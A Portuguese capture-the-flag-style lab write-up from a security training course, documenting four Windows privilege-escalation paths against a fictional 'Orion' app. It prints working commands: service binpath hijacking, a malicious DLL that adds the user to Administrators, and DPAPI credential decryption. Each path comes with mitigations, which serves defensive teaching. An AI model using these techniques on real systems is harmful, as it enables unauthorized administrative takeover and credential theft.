# Módulo 9-10 — Pós-Exploração: Elevação de Privilégios no Windows (Orion)

Atividade prática do Processo de Capacitação e Seleção da Pacific, módulo de Pós-Exploração. Entregue em 29/10/2026.

O ponto de partida era a sessão de `analista`, conta de baixo privilégio, numa máquina virtual Windows 10 Pro (build 19045). O objetivo era identificar, explorar e documentar caminhos independentes de escalada de privilégio, usando só ferramentas nativas do sistema (`cmd.exe`, PowerShell, `sc.exe`, `schtasks`, `reg`, `icacls`, `wmic`), sem instalar nada nem depender de rede externa. Antes de cada vetor, restaurei o ambiente pro snapshot inicial, garantindo que cada caminho funciona sozinho, sem depender de um achado anterior.

A investigação girou em torno de uma aplicação fictícia chamada Orion, instalada em `C:\ProgramData\Orion\`. Encontrei e documentei quatro caminhos de escalada.

## Vetor 1 — Credencial em texto claro no registro

A presença de um usuário chamado `orionadmin` na lista de contas do sistema chamou atenção pra aplicação Orion. Investigando o registro em busca de configurações relacionadas, encontrei:

```
reg query "HKLM\SOFTWARE\Orion\LegacySupport"
```

```
HKEY_LOCAL_MACHINE\SOFTWARE\Orion\LegacySupport
    Account    REG_SZ    admin2
    Password    REG_SZ    P@c1ficS3cP0sXPLL@bwin102026@#!
```

A senha do usuário `admin2` guardada em texto claro, numa chave acessível a qualquer usuário do sistema. O Windows não restringe leitura em `HKLM\SOFTWARE` por padrão, então qualquer conta autenticada consegue consultar esse caminho. Com a senha em mãos, abri um shell como `admin2`:

```
runas /user:admin2 cmd.exe
```

```
C:\Windows\system32>whoami
desktop-jfoam3o\admin2
```

`whoami /groups` confirmou `BUILTIN\Administradores` na lista, e `net localgroup Administradores` mostrou `admin2` entre os membros.

**Melhoria:** remover a chave `HKLM\SOFTWARE\Orion\LegacySupport` e qualquer outra que guarde credencial em texto claro. Senha de serviço deveria ficar no DPAPI com escopo de usuário, no Windows Credential Manager, ou num cofre dedicado tipo Windows LAPS pra conta local.

## Vetor 2 — Permissão fraca no serviço OrionMaintenance

A enumeração de serviços encontrou o `OrionMaintenance`, rodando como `LocalSystem`, com binário em `C:\ProgramData\Orion\core\OrionMaintenance.exe`. Pra verificar se um usuário comum conseguia mexer na configuração do serviço:

```
sc sdshow OrionMaintenance
```

O retorno já indicava permissão além do esperado pra uma conta sem privilégio. Confirmei na prática, trocando o binário por um teste inofensivo:

```
sc config OrionMaintenance binpath= "cmd.exe /c whoami > C:\Users\analista\Desktop\teste.txt"
```

```
[SC] ChangeServiceConfig ÊXITO
```

Funcionou sem pedir nenhuma elevação. A ACL do objeto de serviço no Service Control Manager permite modificação por usuário comum, então qualquer conta autenticada pode trocar o binário executado pelo serviço, que roda como `LocalSystem`, a conta de maior privilégio local do Windows. Com isso confirmado, fui pro payload de verdade:

```
sc stop OrionMaintenance
sc config OrionMaintenance binpath= "net localgroup Administradores analista /add"
sc start OrionMaintenance
```

O `sc start` retornou erro 1053, porque o payload não é um serviço válido de verdade, mas o comando já tinha executado antes do timeout. Confirmando:

```
net localgroup Administradores
```

```
Membros
-------------------------------------------------------------------------------
admin2
Administrador
analista
orionadmin
```

`analista` na lista de Administradores. Restaurei o binário original ao final (`sc config OrionMaintenance binpath= "C:\ProgramData\Orion\core\OrionMaintenance.exe"`).

**Melhoria:** corrigir a ACL do serviço pra que só SISTEMA e Administradores possam modificar sua configuração (`sc sdset` com a SDDL correta), e mover o binário pra `C:\Program Files\`, onde usuário comum não tem escrita, como camada extra.

## Vetor 3 — DLL Hijacking via OrionTelemetry.dll

A tarefa agendada `\Orion\DllCheck` chamou atenção por rodar `C:\ProgramData\Orion\core\dll_check.exe` como SISTEMA a cada dois minutos:

```
schtasks /query /tn "\Orion\DllCheck" /fo LIST /v
```

```
Executar como Usuário:  SISTEMA
Repetir: a cada:         0 hora(s), 2 minuto(s)
```

No mesmo diretório do executável, tinha um arquivo `OrionTelemetry.dll`. Lendo as strings em UTF-16 do `dll_check.exe` (sem precisar de nenhuma ferramenta externa, só PowerShell nativo):

```powershell
$bytes = [System.IO.File]::ReadAllBytes("C:\ProgramData\Orion\core\dll_check.exe")
$text = [System.Text.Encoding]::Unicode.GetString($bytes)
$text -split "`0" | Where-Object { $_ -match "\.(dll|exe)" } | Sort-Object -Unique
```

O resultado trouxe `OrionTelemetry.dll` e `OrionTelemetryCheck`, confirmando que o executável carrega essa DLL em tempo de execução. Verifiquei a permissão do arquivo:

```
icacls "C:\ProgramData\Orion\core\OrionTelemetry.dll"
```

```
C:\ProgramData\Orion\core\OrionTelemetry.dll BUILTIN\Usuários:(M)
                                             BUILTIN\Administradores:(F)
                                             AUTORIDADE NT\SISTEMA:(F)
```

`(M)`, Modify, pra `BUILTIN\Usuários`: qualquer usuário autenticado pode sobrescrever o arquivo. Como o `dll_check.exe` carrega a DLL pelo nome sem checar integridade, bastava trocar o conteúdo por uma versão maliciosa pra rodar código como SISTEMA. Compilei a DLL num Kali Linux:

```c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID r) {
    if (reason == DLL_PROCESS_ATTACH)
     system("net localgroup Administradores analista /add");
    return TRUE;
}
```

```bash
x86_64-w64-mingw32-gcc -shared -o OrionTelemetry.dll analista-admin.c
```

Transferi o arquivo pra VM e sobrescrevi a DLL legítima:

```
copy /y C:\Users\analista\Desktop\OrionTelemetry.dll "C:\ProgramData\Orion\core\OrionTelemetry.dll"
```

Depois de esperar os dois minutos da tarefa disparar:

```
net localgroup Administradores
```

```
Membros
-------------------------------------------------------------------------------
admin2
Administrador
analista
orionadmin
```

`analista` de novo na lista, dessa vez via execução de DLL no contexto de SISTEMA.

**Melhoria:** remover o acesso de escrita de usuário comum na DLL (`icacls ... /remove "BUILTIN\Usuários" /inheritance:d`), implementar verificação de integridade (hash ou assinatura) antes de carregar qualquer DLL, e mover os binários pra `C:\Program Files\`, onde a ACL padrão já restringe escrita.

## Vetor 4 — Descriptografia de credencial via SISTEMA (DPAPI machine scope)

A enumeração dos arquivos da aplicação Orion encontrou um arquivo de credenciais em `C:\ProgramData\Orion\Backup\credentials.bin`. O `settings.json` no mesmo diretório ligava isso à conta `orionadmin`:

```json
{
    "account":  "orionadmin",
    "credential_store":  "credentials.bin",
    "entropy_registry":  "HKLM\\SOFTWARE\\Orion\\BackupAgent\\Seed"
}
```

O log da aplicação confirmou o mecanismo: `"Orion Backup: credential store loaded using Windows Data Protection (machine scope)."` E a chave de entropia usada na cifragem estava acessível no registro:

```
reg query "HKLM\SOFTWARE\Orion\BackupAgent" /v Seed
```

```
Seed    REG_SZ    99ee7691e13c40558814b79472ab5811
```

DPAPI em escopo de máquina permite que um processo rodando como SISTEMA na mesma máquina descriptografe os dados, independente do usuário logado. Como o serviço `OrionMaintenance` já estava comprometido (Vetor 2) e roda como `LocalSystem`, usei esse contexto pra rodar o script de descriptografia:

```powershell
Add-Type -AssemblyName System.Security
$data = [System.IO.File]::ReadAllBytes("C:\ProgramData\Orion\Backup\credentials.bin")
$entropy = [System.Text.Encoding]::ASCII.GetBytes("99ee7691e13c40558814b79472ab5811")
$dec = [System.Security.Cryptography.ProtectedData]::Unprotect(
  $data, $entropy,
  [System.Security.Cryptography.DataProtectionScope]::LocalMachine)
[System.Text.Encoding]::UTF8.GetString($dec) | Out-File "C:\Users\analista\Desktop\orion_creds.txt" -Encoding UTF8
```

```
sc stop OrionMaintenance
sc config OrionMaintenance binpath= "cmd /c start /b powershell -ExecutionPolicy Bypass -File C:\Users\analista\Desktop\decrypt_orion.ps1"
sc start OrionMaintenance
timeout /t 10
type "C:\Users\analista\Desktop\orion_creds.txt"
```

```
P0sL@bW1n-L0c4l_P@c1fic2026
```

Com a senha, abri um shell como `orionadmin`:

```
runas /user:orionadmin cmd.exe
```

```
C:\Windows\system32>whoami
desktop-jfoam3o\orionadmin
```

E `net localgroup Administradores` confirmou `orionadmin` entre os membros.

**Melhoria:** migrar o armazenamento de credencial pra DPAPI com escopo de usuário vinculado à conta de serviço do Orion, corrigir a ACL do `OrionMaintenance` conforme o Vetor 2 (os dois problemas se combinam pra viabilizar esse caminho), e tirar a chave de entropia do registro em texto claro.

## Conclusão

Encontrei e explorei quatro caminhos independentes de escalada, todos alcançáveis a partir da conta `analista` sem ferramenta externa além de um compilador cruzado pra gerar a DLL. Três têm origem direta na aplicação Orion (credencial em texto claro, DLL gravável carregada por tarefa privilegiada, e credencial cifrada com DPAPI de escopo de máquina). O quarto, a permissão fraca no serviço `OrionMaintenance`, foi central duas vezes: como vetor independente e como meio de conseguir o contexto de SISTEMA usado pra descriptografar a credencial do `orionadmin`.

O padrão nos quatro casos é o mesmo: componente do Orion instalado com permissão mais aberta do que precisava, combinado com credencial mal protegida. Nenhum dos vetores dependeu de falha no próprio Windows, todos exploram decisão de configuração que dava pra corrigir sem nenhum impacto funcional na aplicação.

Um quinto caminho previsto no enunciado não foi encontrado dentro do tempo disponível e com as ferramentas nativas usadas.

## O que o feedback trouxe

O professor apontou dois pontos que valem registrar aqui, porque mudam como eu penso sobre o Vetor 4.

O primeiro é sobre a independência dos vetores. Eu usei o acesso como SISTEMA, obtido pela exploração do serviço (Vetor 2), pra rodar o script de descriptografia do DPAPI. Funcionou, mas não era necessário: como a credencial estava protegida por DPAPI em **escopo de máquina**, não de usuário, qualquer processo na mesma máquina consegue descriptografar, porque a chave usada pelo DPAPI nesse escopo vem da máquina, não da conta que está logada. Ou seja, dava pra rodar o mesmo script de descriptografia direto na sessão do `analista`, sem precisar do serviço comprometido antes. A ideia do exercício era mostrar que cada vulnerabilidade é explorável separadamente, e ao encadear os dois (serviço → SISTEMA → DPAPI) eu deixei de demonstrar o Vetor 4 como algo que se sustenta sozinho.

O segundo ponto é sobre um caminho que eu não encontrei: `AlwaysInstallElevated`. É uma política do Windows Installer que, quando ligada tanto em `HKLM` quanto em `HKCU`, faz qualquer pacote `.msi` instalar com privilégio de SISTEMA. Pelo gabarito oficial da Pacific, a VM já vinha com a chave ligada em `HKLM`, faltando só completar o lado `HKCU` (que `analista` tem permissão de escrever) e instalar um `.msi` com uma custom action que adiciona o próprio usuário ao grupo de Administradores. Não cheguei nesse registro durante a enumeração, e é exatamente o tipo de configuração que eu deveria ter verificado, já que outras más configurações do Windows (serviço, tarefa, registro) estavam todas no escopo da investigação.

Fica como lição pro próximo módulo parecido: verificar `AlwaysInstallElevated` em HKLM e HKCU faz parte do checklist básico de enumeração Windows, e DPAPI de escopo de máquina é um vetor que se sustenta sozinho, sem precisar de outro privilégio antes.
